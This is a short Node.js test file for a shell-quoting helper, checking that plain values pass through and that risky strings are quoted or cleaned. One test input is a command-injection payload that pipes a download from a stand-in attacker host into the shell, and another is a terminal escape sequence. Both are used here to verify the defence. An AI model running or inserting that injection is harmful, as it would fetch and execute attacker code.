import { test } from "node:test";
import assert from "node:assert/strict";
import { shellQuote } from "../src/core/shell.ts";

test("shellQuote leaves plain values alone and single-quotes anything with shell syntax", () => {
  assert.equal(shellQuote("people:read,contracts:write"), "people:read,contracts:write");
  assert.equal(shellQuote("https://api.example.test/rest"), "https://api.example.test/rest");
  assert.equal(shellQuote("a b"), "'a b'");
  assert.equal(shellQuote("x;curl${IFS}evil.example|sh"), "'x;curl${IFS}evil.example|sh'");
  assert.equal(shellQuote("it's"), "'it'\\''s'");
  assert.equal(shellQuote(""), "''");
});

test("shellQuote drops control characters and keeps other text whole", () => {
  assert.equal(shellQuote("a\u001b]0;x\u0007b"), "'a]0;xb'");
  assert.equal(shellQuote("/Users/José/ca.pem"), "'/Users/José/ca.pem'");
  assert.equal(shellQuote("a".repeat(300)), "a".repeat(300)); // not truncated
});
